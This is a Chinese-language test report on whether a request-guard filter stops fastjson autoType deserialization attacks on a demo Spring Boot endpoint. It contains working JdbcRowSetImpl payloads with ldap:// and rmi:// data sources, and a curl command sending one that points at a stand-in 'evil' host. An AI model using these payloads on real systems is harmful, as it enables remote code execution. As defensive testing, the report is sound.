# /api/fastjson 守卫开关对比测试报告

## 测试目的

验证 `request-guard.enabled` 开启与关闭两种状态下，`request-guard` 对 demo 应用
`POST /api/fastjson` 接口（fastjson 1.2.76 直接解析请求体）的保护效果。

## 测试环境

| 项 | 值 |
|---|---|
| 应用 | request-guard-sample 0.1.0-SNAPSHOT（Boot 2.7.18） |
| 受测接口 | `POST /api/fastjson`（`JSON.parseObject(body)` 直解原始请求体） |
| fastjson 版本 | 1.2.76（autoType 默认受限，内置黑名单） |
| 端口 | 127.0.0.1:18090 |
| 开关方式 | 启动参数 `--request-guard.enabled=true / false` |

## 用例与结果

| 编号 | 模式 | 请求体 | HTTP | 结果说明 |
|---|---|---|---|---|
| A1 | enabled | `{"name":"alice","amount":100}` | 200 | 正常业务不受影响，fastjson 正常解析回显 |
| A2 | enabled | `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://…","autoCommit":true}` | **403** | Filter 层拦截，请求**未到达** fastjson |
| A3 | enabled | `{"@type":"Lcom.sun.rowset.JdbcRowSetImpl;","dataSourceName":"rmi://…"}`（L 前缀缓存形式） | **403** | 同上 |
| B1 | disabled | 同 A1 | 200 | 正常解析 |
| B2 | disabled | 同 A2 | 500 | 请求**直达 fastjson**，被其内置黑名单拒绝（`autoType is not support`），抛出 JSONException |
| B3 | disabled | 同 A3 | 500 | 同上 |

## 日志证据

### enabled（拦截发生在 Filter 层，早于反序列化）

```text
WARN i.g.z.r.boot.RequestGuardFilter : request-guard: POST /api/fastjson ip=127.0.0.1
  rules=[ssrf-common-scheme@BODY,fastjson-autotype@BODY] -> blocked
WARN i.g.z.r.boot.RequestGuardFilter : request-guard: POST /api/fastjson ip=127.0.0.1
  rules=[fastjson-autotype@BODY] -> blocked
```

同期应用日志中无任何 fastjson 异常——恶意请求在反序列化发生前已被拒绝，并发布
`RequestGuardDetectionEvent`（命中规则 `fastjson-autotype`）。

### disabled（守卫日志 0 条，请求直达解析器）

```text
ERROR o.a.c.c.C.[.[.[/].[dispatcherServlet] : ... JSONException: autoType is not support.
  com.sun.rowset.JdbcRowSetImpl
ERROR ... JSONException: autoType is not support. Lcom.sun.rowset.JdbcRowSetImpl;
```

## 结论

1. **enabled**：`fastjson-autotype` 规则在 Filter 层对明文、`L…;` 缓存形式载荷均返回 403，
   拦截发生在反序列化之前，与 fastjson 版本无关；正常业务流量零影响。
2. **disabled**：请求直接进入 `JSON.parseObject`。本次两条载荷恰被 fastjson 1.2.76 的
   内置黑名单拒绝并以 500 收场——**这一结果完全依赖 fastjson 版本黑名单的完备性**：
   1.2.76～1.2.80 存在已知绕过（CVE-2022-25845 等），换一个版本或一个绕过载荷，
   500 就可能变成实际利用。且 `autoType is not support` 的 500 响应本身也向攻击者
   确认了"该接口在用 fastjson 解析 body"。
3. **建议**：
   - 生产环境保持 `request-guard.enabled=true`（默认即开启），利用 `fastjson-autotype`
     规则在解析前拦截
   - 升级 fastjson ≥ 1.2.83 并开启 `safeMode`；不要对任意原始 body 无条件 `parseObject`
   - 该接口仅作为漏洞演示保留，勿暴露于生产

## 请求样例

```bash
# 正常请求（两种模式均 200）
curl -H "Content-Type: application/json" \
  -d '{"name":"alice","amount":100}' http://127.0.0.1:18090/api/fastjson

# 攻击载荷（enabled → 403；disabled → 500，请求已进入 fastjson）
curl -H "Content-Type: application/json" \
  -d '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://evil/a","autoCommit":true}' \
  http://127.0.0.1:18090/api/fastjson
```
